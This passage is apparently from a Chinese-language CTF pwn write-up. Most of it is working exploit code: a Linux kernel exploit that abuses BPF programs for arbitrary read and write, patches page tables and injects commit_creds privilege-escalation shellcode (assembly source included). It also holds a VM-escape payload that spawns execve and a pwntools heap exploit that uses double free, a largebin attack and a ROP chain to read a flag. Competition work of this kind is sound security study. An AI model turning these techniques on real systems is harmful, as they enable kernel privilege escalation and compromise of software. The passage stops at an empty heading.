 BPF_EXIT_INSN(),
 };

 union bpf_attr prog_attr = {};
 prog_attr.prog_type = BPF_PROG_TYPE_SOCKET_FILTER;
 prog_attr.insn_cnt = sizeof(prog) / sizeof(struct bpf_insn);
 prog_attr.insns = (uintptr_t)prog;
 prog_attr.license = (uintptr_t)"GPL";
 prog_attr.log_level = 2;
 prog_attr.log_buf = (uintptr_t)log_buf;
 prog_attr.log_size = LOG_BUF_SZ;

 int prog_fd = syscall(SYS_bpf, BPF_PROG_LOAD, &prog_attr, sizeof(prog_attr));
 if (prog_fd < 0) {
 puts(log_buf);
 perror("syscall");
 }
 else {
 puts(log_buf);
 }

 return prog_fd;
}

// Create variant program for address leaking
int create_leak_variant_prog(int multiplier, int size) {
 struct bpf_insn prog[] = {
 BPF_MOV64_REG(BPF_REG_9, BPF_REG_1),
 BPF_LD_MAP_FD(BPF_REG_1, map_fd),
 BPF_ST_MEM(BPF_W, BPF_REG_10, -4, 0),
 BPF_MOV64_REG(BPF_REG_2, BPF_REG_10),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4),
 BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, BPF_FUNC_map_lookup_elem),
 BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 1),
 BPF_EXIT_INSN(),

 BPF_MOV64_REG(BPF_REG_8, BPF_REG_0),
 // r4 = *(u64 *)(BPF_REG_8 + random_offset)
 BPF_LDX_MEM(BPF_DW, BPF_REG_4, BPF_REG_8, random_offset),
 BPF_ALU64_IMM(BPF_AND, BPF_REG_4, 0x1),
 BPF_MOV64_REG(BPF_REG_6, BPF_REG_4),
 BPF_ALU64_IMM(BPF_MUL, BPF_REG_4, multiplier),

 BPF_ST_MEM(BPF_DW, BPF_REG_10, -8, 0xCAFE),
 BPF_ST_MEM(BPF_DW, BPF_REG_10, -16, 0xBACA),
 BPF_LD_MAP_FD(BPF_REG_8, map_fd2),
 BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_8, -24),
 BPF_MOV64_REG(BPF_REG_5, BPF_REG_10),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_5, -8),
 BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_5, -32),

 BPF_MOV64_REG(BPF_REG_1, BPF_REG_9),
 BPF_MOV64_IMM(BPF_REG_2, 0),
 BPF_MOV64_REG(BPF_REG_3, BPF_REG_10),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_3, -40),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_4, 8),
 BPF_MOV64_IMM(BPF_REG_5, 1),
 BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, BPF_FUNC_skb_load_bytes_relative),

 BPF_LD_MAP_FD(BPF_REG_9, map_fd2),
 BPF_MOV64_REG(BPF_REG_1, BPF_REG_9),
 BPF_MOV64_REG(BPF_REG_2, BPF_REG_10),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4),
 BPF_ST_MEM(BPF_W, BPF_REG_10, -4, 0),
 BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0,BPF_FUNC_map_lookup_elem),
 BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 1), BPF_EXIT_INSN(),

 BPF_MOV64_IMM(BPF_REG_7, 0),
 BPF_MOV64_REG(BPF_REG_8, BPF_REG_6),
 BPF_MOV64_REG(BPF_REG_4, BPF_REG_6),

 BPF_ALU64_IMM(BPF_ADD, BPF_REG_7, 1),
 BPF_ALU64_REG(BPF_MUL, BPF_REG_4, BPF_REG_7),
 BPF_ALU64_IMM(BPF_MUL, BPF_REG_4, 0x8),
 BPF_LDX_MEM(BPF_DW, BPF_REG_5, BPF_REG_10, -32),
 BPF_ALU64_REG(BPF_ADD, BPF_REG_5, BPF_REG_4),
 BPF_LDX_MEM(BPF_DW, BPF_REG_6, BPF_REG_5, 0),
 BPF_ALU64_REG(BPF_ADD, BPF_REG_0, BPF_REG_4),
 BPF_STX_MEM(BPF_DW, BPF_REG_0, BPF_REG_6, 0),
 BPF_ALU64_REG(BPF_SUB, BPF_REG_0, BPF_REG_4),
 BPF_MOV64_REG(BPF_REG_6, BPF_REG_8),

 BPF_MOV64_IMM(BPF_REG_0, 0),
 BPF_EXIT_INSN(),
 };

 union bpf_attr prog_attr = {};
 prog_attr.prog_type = BPF_PROG_TYPE_SOCKET_FILTER;
 prog_attr.insn_cnt = sizeof(prog) / sizeof(struct bpf_insn);
 prog_attr.insns = (uintptr_t)prog;
 prog_attr.license = (uintptr_t)"GPL";
 prog_attr.log_level = 2;
 prog_attr.log_buf = (uintptr_t)log_buf;
 prog_attr.log_size = LOG_BUF_SZ;

 int prog_fd = syscall(SYS_bpf, BPF_PROG_LOAD, &prog_attr, sizeof(prog_attr));
 if (prog_fd < 0) {
 puts(log_buf);
 perror("syscall");
 exit(0);
 }
 else {
 puts(log_buf);
 }

 return prog_fd;
}

// Execute BPF program test
int run_bpf_test(int prog_fd, char* data_buf, size_t data_size) {
 struct __sk_buff md = {};
 union bpf_attr test_prog = {};
 test_prog.test.data_in = (uint64_t)data_buf;
 test_prog.test.data_size_in = data_size;
 test_prog.test.ctx_in = (uint64_t)&md;
 test_prog.test.ctx_size_in = sizeof(md);
 test_prog.prog_type = BPF_PROG_TEST_RUN;
 test_prog.test.prog_fd = prog_fd;

 uint64_t ret = syscall(SYS_bpf, BPF_PROG_TEST_RUN, &test_prog, sizeof(test_prog));
 if (ret < 0) {
 perror("test run");
 return -1;
 }
 return 0;
}

// Read value from BPF map
uint64_t* read_bpf_value = NULL;
uint64_t* read_from_map(int map_fd, int key) {
 union bpf_attr attr = {};
 attr.map_fd = map_fd;
 attr.key = (uint64_t)&key;
 attr.value = (uint64_t)read_bpf_value;
 // attr.value_size = 0x1000;

 SYSCHK(syscall(SYS_bpf, BPF_MAP_LOOKUP_ELEM, &attr, sizeof(attr)));
 // hexdump(read_bpf_value, 0x50);
 return read_bpf_value;
}

// Create variant program for address leaking
int create_write_prog(int multiplier) {
 struct bpf_insn prog[] = {
 BPF_MOV64_REG(BPF_REG_9, BPF_REG_1),
 BPF_LD_MAP_FD(BPF_REG_1, map_fd),
 BPF_ST_MEM(BPF_W, BPF_REG_10, -4, 0),
 BPF_MOV64_REG(BPF_REG_2, BPF_REG_10),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4),
 BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, BPF_FUNC_map_lookup_elem),
 BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 1),
 BPF_EXIT_INSN(),

 BPF_MOV64_REG(BPF_REG_8, BPF_REG_0),
 BPF_LDX_MEM(BPF_DW, BPF_REG_4, BPF_REG_8, random_offset),
 BPF_ALU64_IMM(BPF_AND, BPF_REG_4, 0x1),
 BPF_ALU64_IMM(BPF_MUL, BPF_REG_4, multiplier),

 BPF_ST_MEM(BPF_DW, BPF_REG_10, -8, 0xCAFE),
 BPF_ST_MEM(BPF_DW, BPF_REG_10, -16, 0xBACA),
 BPF_LD_MAP_FD(BPF_REG_8, map_fd2),
 BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_8, -24),
 BPF_MOV64_REG(BPF_REG_5, BPF_REG_10),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_5, -8),
 BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_5, -32),

 BPF_MOV64_REG(BPF_REG_1, BPF_REG_9),
 BPF_MOV64_IMM(BPF_REG_2, 0),
 BPF_MOV64_REG(BPF_REG_3, BPF_REG_10),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_3, -40),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_4, 8),
 BPF_MOV64_IMM(BPF_REG_5, 1),
 BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, BPF_FUNC_skb_load_bytes_relative),

 BPF_LDX_MEM(BPF_DW, BPF_REG_5, BPF_REG_10, -32),
 BPF_LDX_MEM(BPF_DW, BPF_REG_7, BPF_REG_10, -40),
 BPF_STX_MEM(BPF_DW, BPF_REG_5, BPF_REG_7, 0),

 BPF_MOV64_IMM(BPF_REG_0, 0),
 BPF_EXIT_INSN(),
 };

 union bpf_attr prog_attr = {};
 prog_attr.prog_type = BPF_PROG_TYPE_SOCKET_FILTER;
 prog_attr.insn_cnt = sizeof(prog) / sizeof(struct bpf_insn);
 prog_attr.insns = (uintptr_t)prog;
 prog_attr.license = (uintptr_t)"GPL";
 prog_attr.log_level = 2;
 prog_attr.log_buf = (uintptr_t)log_buf;
 prog_attr.log_size = LOG_BUF_SZ;

 int prog_fd = syscall(SYS_bpf, BPF_PROG_LOAD, &prog_attr, sizeof(prog_attr));
 if (prog_fd < 0) {
 puts(log_buf);
 perror("syscall");
 }
 else {
 puts(log_buf);
 }

 return prog_fd;
}

int prog_fd2 = -1;
int prog_fd3 = -1;
uint64_t* aar(uint64_t addr) {
 char* data_buf2 = (char*)calloc(1, 0x1000);
 uint64_t* payload2 = (uint64_t*)(data_buf2 + 0xe);
 payload2[0] = 0x00000000001234;
 payload2[1] = addr;
 if (run_bpf_test(prog_fd2, data_buf2, 1024) < 0) {
 free(data_buf2);
 return -1;
 }
 return read_from_map(map_fd2, 0);
}

uint64_t aaw(uint64_t addr, uint64_t value) {
 char* data_buf2 = (char*)calloc(1, 0x1000);
 uint64_t* payload2 = (uint64_t*)(data_buf2 + 0xe);
 payload2[0] = value;
 payload2[1] = addr;
 if (run_bpf_test(prog_fd3, data_buf2, 1024) < 0) {
 free(data_buf2);
 return -1;
 }
}
static void win64() {
 char buf[0x100];
 int fd = open("/flag", O_RDONLY);
 if (fd < 0) {
 puts("[-] Lose...");
 }
 else {
 puts("[+] Win!");
 read(fd, buf, 0x100);
 write(1, buf, 0x100);
 puts("[+] Done");
 }
 exit(0);
}

int exp() {
 save_state();
 char* content = calloc(1, 0x10);
 read_bpf_value = calloc(1, 0x10000);
 memcpy(content, "backdoor", 0x8);
 char* addr = calloc(1, 0x100);
 // edit(0);
 show(content, addr);
 uint64_t* u64_addr = (uint64_t*)addr;
 logi("size: 0x%llx\n", u64_addr[0]);
 logi("value: 0x%llx\n", u64_addr[1]);
 logi("offset: 0x%llx\n", u64_addr[2]);
 alloc_size = u64_addr[0];
 value = u64_addr[1];
 random_offset = u64_addr[2] - 0x150; //减去bpf的头
 if ((value & 0x1) != 1) {
 loge("value is %llx, something is wrong\n", value & 0x1);
 return -1;
 }
 // Create BPF maps
 add(0);
 del(0);
 if (create_bpf_maps() < 0) {
 return -1;
 }
 // Create BPF programs
 int prog_fd = create_stack_overflow_prog();
 prog_fd2 = create_leak_variant_prog(0x8, 0x100);
 prog_fd3 = create_write_prog(0x8);
 edit(0);

 char data_buf[4096] = {};
 memset(data_buf, '\xd0', sizeof(data_buf));
 // Execute first program
 if (run_bpf_test(prog_fd, data_buf, 1024) < 0) {
 return -1;
 }
 // Read leaked address
 uint64_t array_map_addr = *(uint64_t*)read_from_map(map_fd2, 0);
 logi("array_map_addr: 0x%llx", array_map_addr);
 if (array_map_addr == 0) {
 loge("[-] Failed to leak array_map_addr");
 return -1;
 }
 kernel_base = aar(array_map_addr)[0] - (0xffffffff8221e880 - 0xffffffff81000000);
 logi("kernel_base: 0x%llx", kernel_base);
 if (kernel_base & 0xfff) {
 loge("[-] kernel_base is not page aligned: 0x%llx", kernel_base);
 return -1;
 }
 uint64_t core_pattern = kernel_base + (0xffffffff82a512a0 - 0xffffffff81000000);
 uint64_t kstrtab_init_pid_ns = kernel_base + (0xffffffff828653e1 - 0xffffffff81000000);
 prctl(PR_SET_NAME, "bubblebu");
 uint64_t current_task_struct = -1;
 uint64_t temp_array_map_addr = array_map_addr - 0x800000;
 logi("temp_array_map_addr: 0x%llx", temp_array_map_addr);
 uint64_t init_pid_ns = kernel_base + (0xffffffff82a508e0 - 0xffffffff81000000);
 logi("init_pid_ns: 0x%llx", init_pid_ns);
 uint64_t xa_head = aar(init_pid_ns + 0x8)[0] & ~2;
 logi("xa_head: 0x%llx", xa_head);
 uint64_t xa_head_next = aar(xa_head + 0x30)[0] & ~2;
 logi("xa_head_next: 0x%llx", xa_head_next);
 uint64_t task_struct_addr = aar(xa_head_next + 0x8)[0];
 task_struct_addr = aar(task_struct_addr + 0x38)[0] & ~2;
 uint64_t task_struct_addr_temp = -1;
 for (int i = 0;i < 0x10;i++) {
 uint64_t temp_addr = aar(task_struct_addr + i * 0x8)[0];
 if (temp_addr) {
 task_struct_addr_temp = temp_addr;
 }
 }
 task_struct_addr = task_struct_addr_temp;
 logi("task_struct_addr: 0x%llx", task_struct_addr_temp);
 uint64_t temp_addr = aar(task_struct_addr + 0x20)[0];
 if (temp_addr != 0) {
 task_struct_addr = temp_addr;
 logi("task_struct_addr updated: 0x%llx", task_struct_addr);
 current_task_struct = task_struct_addr - 0x600;
 }
 else {
 task_struct_addr = aar(task_struct_addr + 0x10)[0];
 logi("task_struct_addr updated: 0x%llx", task_struct_addr);
 current_task_struct = task_struct_addr - 0x5e0;
 }
 logi("current_task_struct: 0x%llx", current_task_struct);
 if (aar(current_task_struct + 1896)[0] != 0x7562656c62627562) {
 loge("[-] current_task_struct.comm is not bubblebu");
 return -1;
 }
 uint64_t current_mm_struct_addr = current_task_struct + 1272;
 uint64_t current_mm_struct = aar(current_mm_struct_addr)[0];
 if (!is_heap_pointer(current_mm_struct)) {
 loge("[-] current_mm_struct is not a heap pointer");
 return -1;
 }
 logi("current_mm_struct: 0x%llx", current_mm_struct);
 uint64_t pgd_addr = current_mm_struct + 128;
 uint64_t pgd = aar(pgd_addr)[0];
 logi("pgd: 0x%llx", pgd);
 page_offset_base = (xa_head_next & 0xfffffffff0000000);
 logi("page_offset_base: 0x%llx", page_offset_base);
 char* mmap_addr = mmap(0x114514000, 0x2000, PROT_READ | PROT_WRITE, MAP_ANONYMOUS | MAP_PRIVATE, -1, 0);
 if (!mmap_addr) {
 perror("mmap");
 return -1;
 }
 uint64_t do_getuid = kernel_base + (0xffffffff810ac010 - 0xffffffff81000000);
 memset(mmap_addr, '\x41', 0x1000);
 logi("mmap_addr: %p", mmap_addr);

 uint64_t mmap_pud_addr = aar(pgd + PGD_ENTRY((uint64_t)mmap_addr) * 0x8)[0] & (~PAGE_ATTR_NX) & ~0xfff;
 mmap_pud_addr += page_offset_base;
 logi("mmap_pud_addr: 0x%llx", mmap_pud_addr);
 logi("pgd_entry: 0x%llx,pud_entry: 0x%llx,pmd_entry: 0x%llx,pte_entry: 0x%llx",
 PGD_ENTRY((uint64_t)mmap_addr), PUD_ENTRY((uint64_t)mmap_addr), PMD_ENTRY((uint64_t)mmap_addr), PTE_ENTRY((uint64_t)mmap_addr));

 uint64_t mmap_pmd_addr = aar(mmap_pud_addr + PUD_ENTRY((uint64_t)mmap_addr) * 0x8)[0] & (~PAGE_ATTR_NX) & ~0xfff;
 mmap_pmd_addr += page_offset_base;
 logi("mmap_pmd_addr: 0x%llx", mmap_pmd_addr);

 uint64_t mmap_pte_addr = aar(mmap_pmd_addr + PMD_ENTRY((uint64_t)mmap_addr) * 0x8)[0] & (~PAGE_ATTR_NX) & ~0xfff;
 mmap_pte_addr += page_offset_base;
 logi("mmap_pte_addr: 0x%llx", mmap_pte_addr);

 uint64_t do_getuid_pud_addr = aar(pgd + 0x8 * PGD_ENTRY((uint64_t)do_getuid))[0] & (~PAGE_ATTR_NX) & ~0xfff;
 do_getuid_pud_addr += page_offset_base;
 logi("do_getuid_addr: 0x%llx", do_getuid);
 logi("do_getuid_pud_addr: 0x%llx", do_getuid_pud_addr);

 uint64_t do_getuid_pmd_addr = aar(do_getuid_pud_addr + PUD_ENTRY((uint64_t)do_getuid) * 0x8)[0] & (~PAGE_ATTR_NX) & ~0xfff;
 do_getuid_pmd_addr += page_offset_base;
 logi("do_getuid_pmd_addr: 0x%llx", do_getuid_pmd_addr);

 uint64_t do_getuid_pte_addr = aar(do_getuid_pmd_addr + PMD_ENTRY((uint64_t)do_getuid) * 0x8)[0] & (~PAGE_ATTR_NX) & ~0xfff;
 logi("do_getuid_pte_addr: 0x%llx", do_getuid_pte_addr);
 uint64_t phy_addr = do_getuid_pte_addr + 0x1000 * PTE_ENTRY((uint64_t)do_getuid_pte_addr);
 phy_addr += 0xac000;
 logi("phy_addr: 0x%llx", phy_addr);
 __pause("debug");
 aaw(mmap_pte_addr + PTE_ENTRY((uint64_t)mmap_addr) * 0x8, phy_addr | 0x8000000000000867);
 // SYSCHK(memset(mmap_addr + (do_getuid & 0xfff), '\x41', 0x40)); /* nop */
 char shellcode[] = { 0xf3, 0x0f, 0x1e, 0xfa, 0xe8, 0x00, 0x00, 0x00, 0x00, 0x41, 0x5f, 0x49, 0x81, 0xef, 0x19, 0xc0, 0x0a, 0x00, 0x49, 0x8d, 0xbf, 0x60, 0x0f, 0xa5, 0x01, 0x49, 0x8d, 0x87, 0xb0, 0x38, 0x0c, 0x00, 0xff, 0xd0, 0xbf, 0x01, 0x00, 0x00, 0x00, 0x49, 0x8d, 0x87, 0xe0, 0x8c, 0x0b, 0x00, 0xff, 0xd0, 0x48, 0x89, 0xc7, 0x49, 0x8d, 0xb7, 0x80, 0x0a, 0xa5, 0x01, 0x49, 0x8d, 0x87, 0x70, 0x16, 0x0c, 0x00, 0xff, 0xd0, 0x49, 0x8d, 0xbf, 0x20, 0xde, 0xb6, 0x01, 0x49, 0x8d, 0x87, 0x40, 0x7c, 0x35, 0x00, 0xff, 0xd0, 0x48, 0x89, 0xc3, 0x48, 0xbf, 0x11, 0x11, 0x11, 0x11, 0x11, 0x11, 0x11, 0x11, 0x49, 0x8d, 0x87, 0xe0, 0x8c, 0x0b, 0x00, 0xff, 0xd0, 0x48, 0x89, 0x98, 0x98, 0x07, 0x00, 0x00, 0x31, 0xc0, 0x48, 0x89, 0x04, 0x24, 0x48, 0x89, 0x44, 0x24, 0x08, 0x48, 0xb8, 0x22, 0x22, 0x22, 0x22, 0x22, 0x22, 0x22, 0x22, 0x48, 0x89, 0x44, 0x24, 0x10, 0x48, 0xb8, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33, 0x48, 0x89, 0x44, 0x24, 0x18, 0x48, 0xb8, 0x44, 0x44, 0x44, 0x44, 0x44, 0x44, 0x44, 0x44, 0x48, 0x89, 0x44, 0x24, 0x20, 0x48, 0xb8, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x48, 0x89, 0x44, 0x24, 0x28, 0x48, 0xb8, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x66, 0x48, 0x89, 0x44, 0x24, 0x30, 0x49, 0x8d, 0x87, 0xe1, 0x16, 0x00, 0x01, 0xff, 0xe0, 0xcc };
 void* p;
 p = memmem(shellcode, sizeof(shellcode), "\x11\x11\x11\x11\x11\x11\x11\x11", 8);
 *(size_t*)p = getpid();
 p = memmem(shellcode, sizeof(shellcode), "\x22\x22\x22\x22\x22\x22\x22\x22", 8);
 *(size_t*)p = (size_t)&win64;
 p = memmem(shellcode, sizeof(shellcode), "\x33\x33\x33\x33\x33\x33\x33\x33", 8);
 *(size_t*)p = user_cs;
 p = memmem(shellcode, sizeof(shellcode), "\x44\x44\x44\x44\x44\x44\x44\x44", 8);
 *(size_t*)p = user_rflags;
 p = memmem(shellcode, sizeof(shellcode), "\x55\x55\x55\x55\x55\x55\x55\x55", 8);
 *(size_t*)p = user_sp;
 p = memmem(shellcode, sizeof(shellcode), "\x66\x66\x66\x66\x66\x66\x66\x66", 8);
 *(size_t*)p = user_ss;
 memcpy(mmap_addr + (do_getuid & 0xfff), shellcode, sizeof(shellcode));
 getuid();
}
int main(int argc, char* argv[]) {
 set_cpu_affinity(0, getpid());
 // init_namespace();
 int err;
 char* buf = calloc(1, 0x4000);
 memset(buf, '\x00', 0x4000);

 nlsock = nl_socket_alloc();
 if (NULL == nlsock) {
 printf("socket error\n");
 return -1;
 }

 err = genl_connect(nlsock);
 if (err != 0) {
 printf("netlink connect error\n");
 nl_socket_free(nlsock);
 return 0;
 }
 famid = genl_ctrl_resolve(nlsock, "easynetlink");
 if (famid <= 0)
 logw("not get family id: %d\n", famid);
 else
 logi("family id: %d\n", famid);
 exp();
}
```

gen.py

```
from pwn import *
context.arch = "amd64"
shellcode = asm(open("shellcode.S").read())
s = ", ".join(map(lambda c: f"0x{c:02x}", shellcode))
print(s)

buf = open("exp.c").read().replace("####SHELLCODE####", s)
open("exploit.c", "w").write(buf)
```

shellcode.S

```
init_cred = 0x1a50f60
commit_creds = 0x0c38b0
find_task_by_vpid = 0x0b8ce0
init_nsproxy = 0x1a50a80
switch_task_namespaces = 0x0c1670
init_fs = 0x1b6de20
copy_fs_struct = 0x357c40
kpti_bypass = 0x10016e1
do_sys_vfork = 0x08e7a0
_start:
 endbr64
 call a
a:
 pop r15
 sub r15, 0xac019

 lea rdi, [r15 + init_cred]
 lea rax, [r15 + commit_creds]
 call rax

 mov edi, 1
 lea rax, [r15 + find_task_by_vpid]
 call rax

 mov rdi, rax
 lea rsi, [r15 + init_nsproxy]
 lea rax, [r15 + switch_task_namespaces]
 call rax

 lea rdi, [r15 + init_fs]
 lea rax, [r15 + copy_fs_struct]
 call rax
 mov rbx, rax

 mov rdi, 0x1111111111111111
 lea rax, [r15 + find_task_by_vpid]
 call rax

 mov [rax + 1944], rbx

 xor eax, eax
 mov [rsp+0x00], rax
 mov [rsp+0x08], rax
 mov rax, 0x2222222222222222 
 mov [rsp+0x10], rax
 mov rax, 0x3333333333333333 
 mov [rsp+0x18], rax
 mov rax, 0x4444444444444444
 mov [rsp+0x20], rax
 mov rax, 0x5555555555555555
 mov [rsp+0x28], rax
 mov rax, 0x6666666666666666
 mov [rsp+0x30], rax
 lea rax, [r15 + kpti_bypass]
 jmp rax
 int3
```

### wm_eat_some_qanux

程序实现了一个vm，使用的是类arm64的输入，如 add x1, x1, #0

漏洞出现在 bl``beq 等存储返回地址的跳转中，没有对栈指针做越界检查，造成栈指针越界

这样就可以调用 svc 指令

exp

```
add x1, x1, #0
cmp x30, x31
beq 1
push x1
push x1
push x1
push x1
push x1
push x1
push x1
add x2, x2, #0xfd
lsl x2, #12
add x2, x2, #0x8d0
push x2
add x3, x3, #0x9
lsl x3, #12
add x3, x3, #0x821
lsl x3, #12
add x3, x3, #0x70
push x3
push x4
sub x10, x10, x10
sub x11, x11, x11
sub x12, x12, x12
sub x13, x13, x13
add x10, x10, #0x3b
add x11, x11, #0x687
lsl x11, #12
add x11, x11, #0x32f
lsl x11, #12
add x11, x11, #0x6e6
lsl x11, #12
add x11, x11, #0x962
lsl x11, #8
add x11, x11, #0x2f
b 36
svc
EOF
```

### PaluSimulator

#### Compile

SourceCode

On Ubuntu25.04

gcc version 14.2.0 (Ubuntu 14.2.0-19ubuntu2)

g++ -O3 -static-libstdc++ -static-libgcc -s pwn.cpp -o pwn

#### 分析

其实输入一个负数就能看到输出了std::bad_alloc，调试一下可以知道是存在异常处理了。 而且后面还会输出chunk的内容，原因就是异常处理没有return而是可以继续执行。 循环的函数的流程就是： 输入size->申请空间->写入内容->输出内容->释放空间。

申请chunk的时候检测如果申请的大小是8就会直接使用那个栈上指针进行存储，而不是通过new申请堆块了。

#### 解题

程序循环的函数中，很多变量都没有初始化，导致栈上残留的都是上一轮循环的变量。

程序触发异常的时候try catch处理异常没有直接return，而是允许继续执行，加上析构前free前使用std::fill用00清空chunk的数据，在栈上如果有残留被free的chunk的指针会构成tcache上的double free（总的流程就是free-fill00-free）。可以利用这个漏洞将tcache填满，溢出到其他bin里面。

有意思的是，在O3或者O2优化下，析构函数中 flags|=FREEDBUF; 操作会被优化掉，但是O1就不会，所以O2或者O3下FREEDBUF标志不会被设置，这也就是导致FREEDBUF这个用于防止double free检测无效的原因。所以程序源码在这里就有一些误导性。

这一点可以看下面这两张图，第一张是O1编译下demo的析构函数，第二张是O3编译下demo的析构函数：

触发异常只需要size为负数即可。(这个异常处理的逻辑是在0x18EB6)

执行完对异常处理的chunk进行free操作后就跑到循环的函数里面继续执行下面的输出内容的操作了。

触发异常会申请一个0x90的chunk，里面有elf地址、heap地址、栈地址（正好是栈顶），这个chunk在异常处理结束后会被free，利用上面异常处理没有直接return的漏洞可以泄漏这个chunk的内容，拿到elf地址、栈地址等。

程序看似限制申请chunk的大小，实际上因为有负数的漏洞的存在，某些负数乘8之后进行整数溢出可以得到一个较大的正数，比如size_t((0x8000000000000000+0x400/8)*8)=0x400，可以实现任意size的chunk的申请。

如果read函数第三个参数初始化是一个很小的数值，而且后续还会和size去min，不足以溢出，没有办法在tcache原本存在chunk的情况下获得任意地址申请，因此要想办法构造堆溢出。 现在已有的堆溢出就是：如果0x90的tcache存储的是一个小chunk，比如0x30，在异常处理的时候就会写入多余0x30的东西，导致堆溢出。

选择largebin attack劫持“Hack”选项调用的read函数的第三个参数，进行堆溢出写：

先用0x90的堆块填满其tcache溢出到unsortedbin，对这个0x90的chunk进行切割，导致实际0x90的tcache的堆块缩小，正好可以控制异常处理堆块里面的栈地址（恰好是栈顶）落在剩下chunk的bk_nextsize的地方，而且栈顶+0x20正好就是后面read函数第三个参数，可以劫持它实现堆溢出写。

largebin attack写入用于read的栈上变量后，每次申请chunk都会对read的这个参数取min导致我们还需要一次负数的漏洞让这个变量大小仍然可以满足越界写。

之后劫持tcache fd即可写栈劫持没有canary的函数的返回地址(比如fread函数)进行ROP打ORW拿flag。

程序编译的时候把libstdc++和libgcc编译进来了，就有了很多好用的gadget，ORW的函数也不需要到libc找了，ELF中就有，方便写ROP。

exp.py

```
from pwn import*
from Crypto.Util.number import long_to_bytes,bytes_to_long

context.log_level='debug'
context(arch='amd64',os='linux')
context.terminal=['tmux','splitw','-h']

ELFpath = './pwn'
p=process(ELFpath)

rut=lambda s :p.recvuntil(s,timeout=0.3)
ru=lambda s :p.recvuntil(s)
r=lambda n :p.recv(n)
sl=lambda s :p.sendline(s)
sls=lambda s :p.sendline(str(s))
sla=lambda con,s :p.sendlineafter(con,s)
sa=lambda con,s :p.sendafter(con,s)
ss=lambda s :p.send(str(s))
s=lambda s :p.send(s) 
uu64=lambda data :u64(data.ljust(8,'\x00'))
it=lambda :p.interactive()
b=lambda :gdb.attach(p)
bp=lambda bkp:gdb.attach(p,'b *'+str(bkp))
get_leaked_libc = lambda :u64(ru(b'\x7f')[-6:].ljust(8,b'\x00'))

def ptrxor(pos,ptr):
 return p64((pos >> 12) ^ ptr)
scr='''
b *(&fread+238)
'''
def add(size,con=b'a'):
 if size==-1:
 p.sendlineafter("How many affairs :","-1")
 return 
 con=b'\xde'*((size*8)&0xffffffffffffffff-1)
 print(hex((size*8)&0xffffffffffffffff))
 print(hex((size*8)))

 p.sendlineafter("How many affairs :",str(size))
 p.sendlineafter("TodoList :",con)
def addvul(size,con):
 if size==-1:
 p.sendlineafter("How many affairs :","-1")
 return 
 print(hex((size*8)&0xffffffffffffffff))
 print(hex((size*8)))

 p.sendlineafter("How many affairs :",str(size))
 p.sendafter("TodoList :",con)

add(0x80//8)

add(-1)
p.recvuntil("Your TodoList: ")
p.recv(8)
p.recv(8)
p.recv(0x40)
elf_base=u64(p.recv(8))-0x5edae738feb6+0x5edae7377000
heap_base=u64(p.recv(8))-0x5e94c722b330+0x5e94c7219000
p.recv(0x8)
p.recv(0x10)
stk_addr=u64(p.recv(8))
import ctypes
def to_int64(x):
 return ctypes.c_longlong(x & 0xFFFFFFFFFFFFFFFF).value
for i in range(5):
 add(-1)

add(0x210//8)
add(0x1f0//8)
add(0xf0//8)

add(0x1e0//8)
add(0x250//8)

add(0xe0//8)
add(0xd0//8)
add(0xc0//8)

add(-1)

add(0x1e0//8)
for i in range(7):
 add(-1)

add(0x250//8)
for i in range(7):
 add(-1)

add(to_int64(0x8000000000000000+0x3f0//8))
for i in range(6):
 add(-1)

add(0x1f0//8)
for i in range(7):
 add(-1)

add(0x210//8)
for i in range(7):
 add(-1)

add(0x80//8)

add(-1)

add(0x58//8)
add(to_int64(0x8000000000000000+0x500//8))
add(to_int64(0x8000000000000000+0x3f0//8))

add(-1)

add(to_int64(0x8000000000000000+0x500//8))

payload=b'\x08'

addvul(to_int64(0x8000000000000000+0xd0//8),payload.ljust(0xd0-1))
hppld=b'a'*0xd8+p64(0x31)+ptrxor(heap_base-0x5be4dbfb3000+0x5be4dbfc5e78,stk_addr-0x70 )
p.sendlineafter("You realized that you must do something...",hppld)
add(0xc0//8)
rop=ROP(ELFpath)
pop_rdi=elf_base+rop.rdi.address
pop_rsi=elf_base+rop.rsi.address
mov_rdx_rdi=elf_base+0x07f096
elf=ELF(ELFpath)
elf.address=elf_base
open_addr=elf.sym["open"]
read_addr=elf.sym["read"]
write_addr=elf.sym["write"]
for x in elf.search("flag"):
 flag_str=x
 break
buf=heap_base+0x1000
payload=p64(pop_rdi)+p64(flag_str)+p64(pop_rsi)+p64(0)+p64(open_addr)
payload+=p64(pop_rdi)+p64(0x100)+p64(mov_rdx_rdi)+p64(pop_rdi)+p64(3)+p64(pop_rsi)+p64(buf)+p64(read_addr)
payload+=p64(pop_rdi)+p64(1)+p64(write_addr)
addvul(0xc0//8,(b'a'*7+payload).ljust(0xc0-1))

print(hex(elf_base))
print(hex(stk_addr))

p.interactive()
```

但是这题也有非预期，比如read函数忘记检查buf是位于栈还是位于堆。这可以参考0xFFF的wp。

还有更简单的就是因为read的nbytes初始其实是很大的数值，题目中也没有初始化，导致可以一直使用负数维持住这个溢出的条件，直接拿地址后直接溢出劫持size和fd，再申请一下就可以ROP了，可以参考这个： exp1

### Aberration

#### Solution Outline

